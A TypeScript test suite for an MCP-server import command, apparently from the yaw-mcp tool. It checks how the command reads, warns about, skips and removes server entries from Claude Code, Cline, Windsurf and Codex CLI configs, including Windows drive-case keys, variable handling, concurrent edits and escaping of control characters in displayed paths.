      home: synthHome,
    });
    const projectKey = localPath.containerPath[1];
    expect(projectKey).toMatch(/^[A-Z]:\//);
    const lowerKey = projectKey[0].toLowerCase() + projectKey.slice(1);
    writeClaudeCode({
      // yaw-mcp wired at user scope, so the removal step is reached at all.
      mcpServers: { mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] } },
      projects: { [lowerKey]: { mcpServers: { github: { command: "npx", args: ["-y", "gh"] } } } },
    });
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      scope: "local",
      projectDir: synthCwd,
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    expect(cap.text()).not.toMatch(/Nothing to import/);
    expect(bundles().length).toBe(1);
    const after = JSON.parse(readFileSync(join(synthHome, ".claude.json"), "utf8"));
    // Removed from the key it was READ from. Deleting from the canonical key
    // instead would have left the client launching every imported server
    // alongside yaw-mcp -- the exact duplicate-broker state the removal exists
    // to prevent.
    expect(Object.keys(after.projects[lowerKey].mcpServers)).toEqual([]);
  });
});

describe("runImport -- a client's OWN spelling of an entry, through the row's transform", () => {
  it("imports a Cline entry stored in its nested transport form", async () => {
    // Cline writes `{ transport: { command, args } }` alongside the flat
    // shape, and the importer reads only the flat one. Before the entry went
    // through `importViewOf` -- which applies the row's `normalize` hook --
    // such a server had no `command` at the top level and was reported
    // "Skipped (no command or url to launch)": a real, launchable server the
    // user could see in Cline, refused by name with nothing to do about it.
    const settings = join(synthHome, ".cline", "data", "settings");
    mkdirSync(settings, { recursive: true });
    writeFileSync(
      join(settings, "cline_mcp_settings.json"),
      `${JSON.stringify(
        {
          mcpServers: {
            // The broker, so the removal step is reachable at all.
            mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
            nested: { transport: { command: "node", args: ["server.js"], env: { TOKEN: "t" } } },
          },
        },
        null,
        2,
      )}\n`,
    );
    const cap = capture();
    const r = await runImport({ clientId: "cline", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(r.exitCode).toBe(0);
    expect(cap.errText()).not.toMatch(/no command or url to launch/);
    const imported = bundles();
    expect(imported.length).toBe(1);
    expect(imported[0].command).toBe("node");
    expect(imported[0].args).toEqual(["server.js"]);
    expect(imported[0].env).toEqual({ TOKEN: "t" });
  });
});

describe("runImport -- the wired-in SEARCH folds the drive-letter case too", () => {
  // The search that decides whether removing the originals is safe reads the
  // client's OTHER scopes, and it has to fold the same way the source read
  // does: a broker entry an older version wrote under `projects["c:/repo"]`
  // wires the client just as much as one under `projects["C:/repo"]`. Without
  // that fold the removal is REFUSED -- "no yaw-mcp entry in ..." -- over a
  // file that does hold one, and the user is sent to re-run an install that
  // already ran. Win32-only for the same reason as the case above: on POSIX
  // "c:/x" is not a drive path, so no drive key is ever built.
  it.runIf(process.platform === "win32")("finds the broker under a drive-case sibling of another scope", async () => {
    const localPath = resolveInstallPath({
      clientId: "claude-code",
      scope: "local",
      os: CURRENT_OS,
      projectDir: synthCwd,
      home: synthHome,
    });
    const projectKey = localPath.containerPath[1];
    expect(projectKey).toMatch(/^[A-Z]:\//);
    const lowerKey = projectKey[0].toLowerCase() + projectKey.slice(1);
    // The servers to import live in the PROJECT file; the broker lives only in
    // ~/.claude.json under the lower-case spelling of this project's key --
    // i.e. in a container no un-folded read of any searched scope would see.
    writeFileSync(
      join(synthCwd, ".mcp.json"),
      `${JSON.stringify({ mcpServers: { github: { command: "npx", args: ["-y", "gh"] } } }, null, 2)}\n`,
    );
    writeClaudeCode({
      projects: { [lowerKey]: { mcpServers: { mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] } } } },
    });
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      scope: "project",
      projectDir: synthCwd,
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    expect(cap.errText()).not.toMatch(/Not removing the originals/);
    expect(bundles().length).toBe(1);
    // Reached through a container that is not the one the servers came from,
    // so the run says which -- and the originals are gone.
    expect(cap.text()).toMatch(/Reached through the yaw-mcp entry in/);
    const after = JSON.parse(readFileSync(join(synthCwd, ".mcp.json"), "utf8"));
    expect(Object.keys(after.mcpServers)).toEqual([]);
  });

  it.runIf(process.platform === "win32")(
    "finds the broker under a drive-case sibling of the IMPORTED container",
    async () => {
      // The imported container is searched first, from the view already in
      // hand -- and that view is ONE sibling. The servers sit under the
      // canonical key and the broker under the other case of the same
      // project, in the same file: without the fold on this container too,
      // the removal was refused over a file that holds the entry.
      const localPath = resolveInstallPath({
        clientId: "claude-code",
        scope: "local",
        os: CURRENT_OS,
        projectDir: synthCwd,
        home: synthHome,
      });
      const projectKey = localPath.containerPath[1];
      expect(projectKey).toMatch(/^[A-Z]:\//);
      const lowerKey = projectKey[0].toLowerCase() + projectKey.slice(1);
      writeClaudeCode({
        projects: {
          [projectKey]: { mcpServers: { github: { command: "npx", args: ["-y", "gh"] } } },
          [lowerKey]: { mcpServers: { mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] } } },
        },
      });
      const cap = capture();
      const r = await runImport({
        clientId: "claude-code",
        scope: "local",
        projectDir: synthCwd,
        home: synthHome,
        cwd: synthCwd,
        removeOriginals: true,
        ...cap,
      });
      expect(r.exitCode).toBe(0);
      expect(cap.errText()).not.toMatch(/Not removing the originals/);
      const after = JSON.parse(readFileSync(join(synthHome, ".claude.json"), "utf8"));
      expect(Object.keys(after.projects[projectKey].mcpServers)).toEqual([]);
      // The broker's own container is untouched.
      expect(Object.keys(after.projects[lowerKey].mcpServers)).toEqual(["mcp"]);
    },
  );
});

describe("runImport -- an entry with BOTH command and url is imported as local, and says what it dropped", () => {
  it("warns naming the url, and the entry lands with the command", async () => {
    writeClaudeCode({
      mcpServers: {
        mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
        both: { command: "npx", args: ["-y", "both-mcp"], url: "https://both.test/mcp" },
      },
    });
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(r.exitCode).toBe(0);
    expect(cap.errText()).toMatch(
      /warning: .*ignoring 'url' on "both" \(the entry also has a command, so it is imported as a local stdio server\) -- https:\/\/both\.test\/mcp was not carried over/,
    );
    const row = bundles().find((s) => s.namespace === "both");
    expect(row?.command).toBe("npx");
    expect(row?.url).toBeUndefined();
    expect(row?.type).toBe("local");
  });

  it("does not refuse the server over a ${...} in the url it leaves behind", async () => {
    // Claude Code interprets `${VAR}`, so an unresolvable span in a carried
    // string refuses the server. The url is not carried, and its span used to
    // refuse the server anyway -- with a "local server" hint.
    writeClaudeCode({
      mcpServers: {
        mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
        both: { command: "npx", args: ["-y", "both-mcp"], url: "https://both.test/mcp?k=${BOTH_KEY}" },
      },
    });
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(r.exitCode).toBe(0);
    expect(cap.errText()).not.toMatch(/Skipped/);
    expect(cap.errText()).toMatch(/ignoring 'url' on "both"/);
    const row = bundles().find((s) => s.namespace === "both");
    expect(row?.command).toBe("npx");
    expect(row?.url).toBeUndefined();
  });

  it("does not warn that a left-behind url's ${...} was carried across as text", async () => {
    // Windsurf's entries are not interpreted, so a span in a CARRIED string is
    // warned about as literal text. The dropped url carries nothing.
    const windsurf = resolveInstallPath({
      clientId: "windsurf",
      scope: "user",
      os: CURRENT_OS,
      home: synthHome,
    }).absolute;
    mkdirSync(dirname(windsurf), { recursive: true });
    writeFileSync(
      windsurf,
      JSON.stringify({
        mcpServers: { both: { command: "npx", args: ["-y", "both-mcp"], url: "https://both.test/${REGION}/mcp" } },
      }),
    );
    const cap = capture();
    const r = await runImport({ clientId: "windsurf", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(r.exitCode).toBe(0);
    expect(cap.errText()).not.toContain("as literal text");
    expect(cap.errText()).toMatch(
      /ignoring 'url' on "both" .* https:\/\/both\.test\/\$\{REGION\}\/mcp was not carried over/,
    );
    expect(bundles().find((s) => s.namespace === "both")?.command).toBe("npx");
  });
});

describe("runImport -- args the import cannot carry are named, never silently dropped", () => {
  it("names each non-string element by index, and a non-array args", async () => {
    writeClaudeCode({
      mcpServers: {
        mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
        port: { command: "srv", args: ["--port", 8080, "--verbose", null] },
        shapeless: { command: "srv", args: "--port 8080" },
        fine: { command: "srv", args: ["--port", "8080"] },
      },
    });
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(r.exitCode).toBe(0);
    const err = cap.errText();
    expect(err).toMatch(/warning: .*ignoring args\[1\] on "port" \(expected a string value\)/);
    expect(err).toMatch(/warning: .*ignoring args\[3\] on "port" \(expected a string value\)/);
    expect(err).toMatch(
      /warning: .*ignoring 'args' on "shapeless" \(expected an array of strings\) -- the server will start with none of its arguments/,
    );
    expect(err).not.toMatch(/on "fine"/);
    // The import itself is unchanged: the strings survive, in order.
    const rows = bundles();
    expect(rows.find((s) => s.namespace === "port")?.args).toEqual(["--port", "--verbose"]);
    expect(rows.find((s) => s.namespace === "shapeless")?.args).toBeUndefined();
    expect(rows.find((s) => s.namespace === "fine")?.args).toEqual(["--port", "8080"]);
  });
});

describe("runImport -- promptAnswer answers the bundles.json overwrite question too", () => {
  it("'o' overwrites every entry asked about without opening stdin", async () => {
    seedCollision();
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      promptAnswer: "o",
      keepOriginals: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    expect(cap.text()).toContain('Overwriting the "fs" entry in bundles.json.\n');
    expect(bundles().find((s) => s.namespace === "fs")?.args).toEqual([
      "-y",
      "@modelcontextprotocol/server-filesystem",
      "C:/tmp",
    ]);
  });

  it("'s' (or anything else) skips it, and 'a' aborts with nothing written", async () => {
    const seed = seedCollision();
    // "x" is the "anything else": an answer the prompt does not recognise.
    for (const answer of ["s", "x"]) {
      writeFileSync(seed.bundlesPath, seed.bundlesBefore);
      const skip = capture();
      const r1 = await runImport({
        clientId: "claude-code",
        home: synthHome,
        cwd: synthCwd,
        promptAnswer: answer,
        keepOriginals: true,
        ...skip,
      });
      expect(r1.exitCode).toBe(0);
      expect(skip.text()).toContain('Left the "fs" entry in bundles.json as it is -- fs is not imported.\n');
      expect(bundles().find((s) => s.namespace === "fs")?.args).toEqual([
        "-y",
        "@modelcontextprotocol/server-filesystem",
        "D:/mydata",
      ]);
    }
    // Reset and abort.
    writeFileSync(seed.bundlesPath, seed.bundlesBefore);
    const abort = capture();
    const r2 = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      promptAnswer: "a",
      keepOriginals: true,
      ...abort,
    });
    expect(r2.exitCode).toBe(1);
    expect(abort.errText()).toContain("yaw-mcp import: Aborted. Nothing was written.\n");
    expect(r2.written).toEqual([]);
    expect(readFileSync(seed.bundlesPath, "utf8")).toBe(seed.bundlesBefore);
  });
});

describe("runImport -- a Cline ${env:NAME} is refused by name, not imported verbatim", () => {
  it("skips the server carrying one and still imports its neighbours", async () => {
    // Cline expands `${env:NAME}` itself and yaw-mcp does not, so the entry
    // used to be copied across with the literal text -- and --remove-originals
    // then deleted the working Cline entry it was copied from.
    const settings = join(synthHome, ".cline", "data", "settings");
    mkdirSync(settings, { recursive: true });
    const file = join(settings, "cline_mcp_settings.json");
    writeFileSync(
      file,
      `${JSON.stringify(
        {
          mcpServers: {
            mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
            needsenv: { command: "node", args: ["a.js"], env: { TOKEN: "${env:MY_TOKEN}" } },
            // Not a Cline variable: literal text to Cline, so literal here.
            literal: { command: "node", args: ["${notAVariable}/b.js"] },
          },
        },
        null,
        2,
      )}\n`,
    );
    const cap = capture();
    const r = await runImport({ clientId: "cline", home: synthHome, cwd: synthCwd, removeOriginals: true, ...cap });
    expect(r.exitCode).toBe(0);
    const rows = bundles();
    expect(rows.map((s) => s.namespace)).toEqual(["literal"]);
    expect(rows[0].args).toEqual(["${notAVariable}/b.js"]);
    expect(cap.errText()).toMatch(/Skipped \(Cline expands these variables itself/);
    expect(cap.errText()).toContain("needsenv");
    expect(cap.errText()).toContain("${env:MY_TOKEN}");
    // The skipped server is still Cline's to launch: it was not removed.
    const after = JSON.parse(readFileSync(file, "utf8"));
    expect(Object.keys(after.mcpServers).sort()).toEqual(["mcp", "needsenv"]);
  });
});

describe("runImport -- the removal works on the file as it is NOW, not as the plan read it", () => {
  /** Runs `edit` at the moment the "still launches" line prints: after every
   *  bundles.json write and before the removal -- the window a prompt holds
   *  open while the client goes on rewriting its own config. */
  function editBeforeRemoval(edit: () => void) {
    const cap = capture();
    let done = false;
    return {
      ...cap,
      out: (s: string) => {
        cap.out(s);
        if (!done && s.includes("still launches")) {
          done = true;
          edit();
        }
      },
    };
  }

  it("keeps what the client wrote to its config while the import was running", async () => {
    const path = writeClaudeCode(WIRED);
    const cap = editBeforeRemoval(() => {
      const now = JSON.parse(readFileSync(path, "utf8"));
      now.numStartups = 42;
      now.mcpServers.added = { command: "node", args: ["new.js"] };
      writeFileSync(path, JSON.stringify(now, null, 2));
    });
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      out: cap.out,
      err: cap.err,
    });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(path, "utf8"));
    expect(after.numStartups).toBe(42);
    expect(Object.keys(after.mcpServers).sort()).toEqual(["added", "mcp"]);
  });

  it("leaves, and names, an entry that changed after it was read", async () => {
    const path = writeClaudeCode(WIRED);
    const cap = editBeforeRemoval(() => {
      const now = JSON.parse(readFileSync(path, "utf8"));
      now.mcpServers.github.args = ["-y", "a-different-server"];
      writeFileSync(path, JSON.stringify(now, null, 2));
    });
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      out: cap.out,
      err: cap.err,
    });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(path, "utf8"));
    expect(Object.keys(after.mcpServers).sort()).toEqual(["github", "mcp"]);
    expect(after.mcpServers.github.args).toEqual(["-y", "a-different-server"]);
    expect(cap.errText()).toMatch(/changed there after the import read it: github/);
  });

  it("removes nothing when the yaw-mcp entry itself was removed after it was read", async () => {
    // The wiring used to be judged only from the plan's view, so the
    // originals came out even though the client could now reach none of them.
    const path = writeClaudeCode(WIRED);
    const cap = editBeforeRemoval(() => {
      const now = JSON.parse(readFileSync(path, "utf8"));
      delete now.mcpServers.mcp;
      writeFileSync(path, JSON.stringify(now, null, 2));
    });
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      out: cap.out,
      err: cap.err,
    });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(path, "utf8"));
    expect(Object.keys(after.mcpServers).sort()).toEqual(["github", "linear"]);
    expect(cap.errText()).toMatch(
      /Not removing the originals: the yaw-mcp entry in .* is no longer there -- no yaw-mcp entry in .*Run `yaw-mcp install claude-code` first/,
    );
    expect(cap.text()).not.toMatch(/Removed \d+ entr/);
    // The import itself stands.
    expect(
      bundles()
        .map((s) => s.namespace)
        .sort(),
    ).toEqual(["github", "linear"]);
  });

  it("still removes when the yaw-mcp entry was only rewritten meanwhile", async () => {
    const path = writeClaudeCode(WIRED);
    const cap = editBeforeRemoval(() => {
      const now = JSON.parse(readFileSync(path, "utf8"));
      now.mcpServers.mcp.args = ["-y", "@yawlabs/mcp@1.2.3"];
      writeFileSync(path, JSON.stringify(now, null, 2));
    });
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      out: cap.out,
      err: cap.err,
    });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(path, "utf8"));
    expect(Object.keys(after.mcpServers)).toEqual(["mcp"]);
  });

  it("says an entry the client deleted meanwhile is gone, not left behind", async () => {
    const path = writeClaudeCode(WIRED);
    const cap = editBeforeRemoval(() => {
      const now = JSON.parse(readFileSync(path, "utf8"));
      delete now.mcpServers.github;
      writeFileSync(path, JSON.stringify(now, null, 2));
    });
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      out: cap.out,
      err: cap.err,
    });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(path, "utf8"));
    expect(Object.keys(after.mcpServers)).not.toContain("github");
    expect(cap.errText()).toMatch(/already gone from .*removed there after the import read it: github/);
    // Nothing is left in the file and there is no current entry to re-import.
    expect(cap.errText()).not.toMatch(/left in .*: github/);
    expect(cap.errText()).not.toContain("Re-run the import to pick up");
  });

  it("removes nothing when the file stopped parsing in the meantime", async () => {
    const path = writeClaudeCode(WIRED);
    const cap = editBeforeRemoval(() => writeFileSync(path, "{ not json"));
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      out: cap.out,
      err: cap.err,
    });
    expect(r.exitCode).toBe(0);
    expect(readFileSync(path, "utf8")).toBe("{ not json");
    expect(r.written).not.toContain(path);
    expect(cap.errText()).toMatch(/nothing was removed from it/);
  });
});

describe("runImport -- the removal question shows the config path the way every other line does", () => {
  it("escapes a bidi control in the path instead of handing it to the terminal", async () => {
    // U+202E (right-to-left override) is a legal filename character on every
    // OS, Windows included, and a terminal ACTS on it: the path in the one
    // question that authorizes a removal would be shown reordered. Built from
    // its code so no control character sits in this file.
    const rlo = String.fromCharCode(0x202e);
    const home = join(synthHome, `ho${rlo}me`);
    mkdirSync(home);
    const path = join(home, ".claude.json");
    writeFileSync(path, JSON.stringify(WIRED, null, 2));
    const stdin = new PassThrough();
    const shown: string[] = [];
    let answered = false;
    const stdout = new Writable({
      write(chunk: Buffer, _enc, cb): void {
        shown.push(chunk.toString());
        if (!answered && shown.join("").includes("[y/N]")) {
          answered = true;
          setImmediate(() => stdin.end("n\n"));
        }
        cb();
      },
    });
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home,
      cwd: synthCwd,
      isTTY: true,
      io: { stdin, stdout, terminal: false },
      // The vault offer is a [y/N] of its own and would take the one scripted
      // answer; this test is about the removal question.
      vault: "no",
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const question = shown.join("");
    expect(question).toContain("Remove those 2 entries from ");
    expect(question).not.toContain(rlo);
    expect(question).toContain("ho\\u202eme");
    // Declined, so the client config is as it was.
    expect(Object.keys(JSON.parse(readFileSync(path, "utf8")).mcpServers).sort()).toEqual(["github", "linear", "mcp"]);
  });
});

describe("runImport -- the ImportView fields a forImport hook reports are acted on", () => {
  // Codex CLI's row reads its own entries through `forImport`
  // (target-codex-cli.ts codexImportView), which reports a switched-off
  // server, the keys it could not carry and -- for any row that sets one -- a
  // reason the server cannot be imported at all. The importer used to read the
  // view's `entry` alone, so a server switched off in Codex imported ACTIVE
  // and every dropped key vanished unnamed.

  function writeCodexToml(body: string): string {
    const dir = join(synthHome, ".codex");
    mkdirSync(dir, { recursive: true });
    const path = join(dir, "config.toml");
    writeFileSync(path, body);
    return path;
  }

  it("imports a server Codex stores `enabled = false` as INACTIVE and says how to turn it on", async () => {
    writeCodexToml(
      '[mcp_servers.off]\ncommand = "npx"\nargs = ["-y", "off-server"]\nenabled = false\n\n[mcp_servers.on]\ncommand = "npx"\nargs = ["-y", "on-server"]\n',
    );
    const cap = capture();
    const r = await runImport({
      clientId: "codex-cli",
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      isTTY: false,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const byNs = new Map(bundles().map((s) => [s.namespace, s]));
    expect(byNs.get("off")?.isActive).toBe(false);
    expect(byNs.get("on")?.isActive).toBe(true);
    // The plan line, under the server it is about, and the summary after the
    // write -- both naming the command that turns it on.
    expect(cap.text()).toContain(
      '  off -> off\n    $ npx -y off-server\n    inactive: Codex CLI has it switched off, so it lands "isActive": false and does not load -- `yaw-mcp enable off` turns it on\n',
    );
    expect(cap.text()).toContain(
      "Imported inactive, because Codex CLI has it switched off: off. It does not load until turned on with `yaw-mcp enable <namespace>`.",
    );
    // The active one gets neither line.
    expect(cap.text()).toContain("  on -> on\n    $ npx -y on-server\n\n");
    expect(cap.text()).not.toContain("`yaw-mcp enable on`");
    // Only the active server runs twice; the duplicate-run line names it.
    expect(cap.text()).toContain(
      "Codex CLI still launches that server itself (on), so it would now run twice -- once directly, once through yaw-mcp.",
    );
  });

  // The merge path: bundles.json already holds the server. The two tests above
  // import into an empty file, so they never reach local-bundles' merge.
  const OFF_ENTRY = { namespace: "off", name: "off", type: "local", command: "npx", args: ["-y", "off-server"] };

  it("re-importing a server Codex now switches off turns an ACTIVE stored entry off, and the diff shows it", async () => {
    writeBundles([{ ...OFF_ENTRY, isActive: true }]);
    writeCodexToml('[mcp_servers.off]\ncommand = "npx"\nargs = ["-y", "off-server"]\nenabled = false\n');
    const cap = capture();
    const r = await runImport({
      clientId: "codex-cli",
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      isTTY: false,
      force: true,
      ...cap,
    });
    expect(r.exitCode, cap.errText()).toBe(0);
    expect(bundles().find((s) => s.namespace === "off")?.isActive).toBe(false);
    expect(cap.text()).toContain(
      'Overwriting the "off" entry in bundles.json (--force):\n  isActive: would change (value not shown)\n',
    );
  });

  it("an enabled import never re-enables a stored INACTIVE entry", async () => {
    writeBundles([{ ...OFF_ENTRY, isActive: false }]);
    writeCodexToml('[mcp_servers.off]\ncommand = "npx"\nargs = ["-y", "off-server"]\n');
    const cap = capture();
    const r = await runImport({
      clientId: "codex-cli",
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      isTTY: false,
      force: true,
      ...cap,
    });
    expect(r.exitCode, cap.errText()).toBe(0);
    expect(bundles().find((s) => s.namespace === "off")?.isActive).toBe(false);
    // Nor does the diff claim it would: the stored false stands.
    expect(cap.text()).not.toContain("isActive:");
  });

  it("does not claim an all-inactive import runs twice", async () => {
    writeCodexToml('[mcp_servers.off]\ncommand = "npx"\nargs = ["-y", "off-server"]\nenabled = false\n');
    const cap = capture();
    const r = await runImport({
      clientId: "codex-cli",
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      isTTY: false,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    expect(cap.text()).not.toContain("would now run twice");
    expect(cap.text()).toContain(
      "Codex CLI has that server switched off, so it does not run from there either; removing the original only tidies its config.",
    );
  });

  it("names every key Codex's view discarded, beside the env/headers notes", async () => {
    const path = writeCodexToml(
      '[mcp_servers.fs]\ncommand = "npx"\nargs = ["-y", "fs"]\ncwd = "/srv"\nstartup_timeout_sec = 20\n',
    );
    const cap = capture();
    const r = await runImport({ clientId: "codex-cli", home: synthHome, cwd: synthCwd, dryRun: true, ...cap });
    expect(r.exitCode).toBe(0);
    expect(cap.errText()).toBe(
      `warning: ${path}: ignoring 'cwd' on "fs" (a Codex CLI setting bundles.json has no field for) -- it was not carried over\n` +
        `warning: ${path}: ignoring 'startup_timeout_sec' on "fs" (a Codex CLI setting bundles.json has no field for) -- it was not carried over\n`,
    );
  });

  it("skips a server whose view carries a skipReason, by name, with that reason", async () => {
    // No shipped row sets skipReason yet, so the Codex row's hook is wrapped
    // for this one test: the field is the row's to set, and the importer must
    // honour it whichever row does.
    const row = INSTALL_TARGETS.find((t) => t.clientId === "codex-cli") as unknown as { entry: EntryTransform };
    const original = row.entry.forImport;
    if (original === undefined) throw new Error("codex-cli row lost its forImport hook");
    row.entry.forImport = (stored) =>
      stored.command === "ext-only"
        ? { ...original(stored), skipReason: "Codex resolves it through an extension" }
        : original(stored);
    try {
      writeCodexToml(
        '[mcp_servers.viaext]\ncommand = "ext-only"\n\n[mcp_servers.fs]\ncommand = "npx"\nargs = ["-y", "fs"]\n',
      );
      const cap = capture();
      const r = await runImport({
        clientId: "codex-cli",
        home: synthHome,
        cwd: synthCwd,
        keepOriginals: true,
        isTTY: false,
        ...cap,
      });
      expect(r.exitCode).toBe(0);
      expect(cap.errText()).toContain(
        "Skipped (Codex CLI says these cannot be imported):\n  viaext: Codex resolves it through an extension\n",
      );
      expect(cap.text()).toContain("Servers to import (1):\n  fs -> fs\n");
      expect(bundles().map((s) => s.namespace)).toEqual(["fs"]);
    } finally {
      row.entry.forImport = original;
    }
  });
});

describe("IMPORT_USAGE -- the vault step it recommends is the one the run prints", () => {
  it("names the one-step `set env.KEY --secret` form for env credentials", () => {
    expect(IMPORT_USAGE).toContain("yaw-mcp set <server> env.KEY --secret");
    expect(IMPORT_USAGE).not.toContain("env.KEY='${secret:NAME}'");
  });

  it("says the value is asked for again, not carried over from the imported entry", () => {
    // `set --secret` reads the value from a prompt or stdin, never from the
    // stored entry, so "moves the credential" with no more said was wrong.
    expect(IMPORT_USAGE.replace(/\s+/g, " ")).toContain("asks for the value again (a no-echo prompt, or piped stdin)");
  });
});
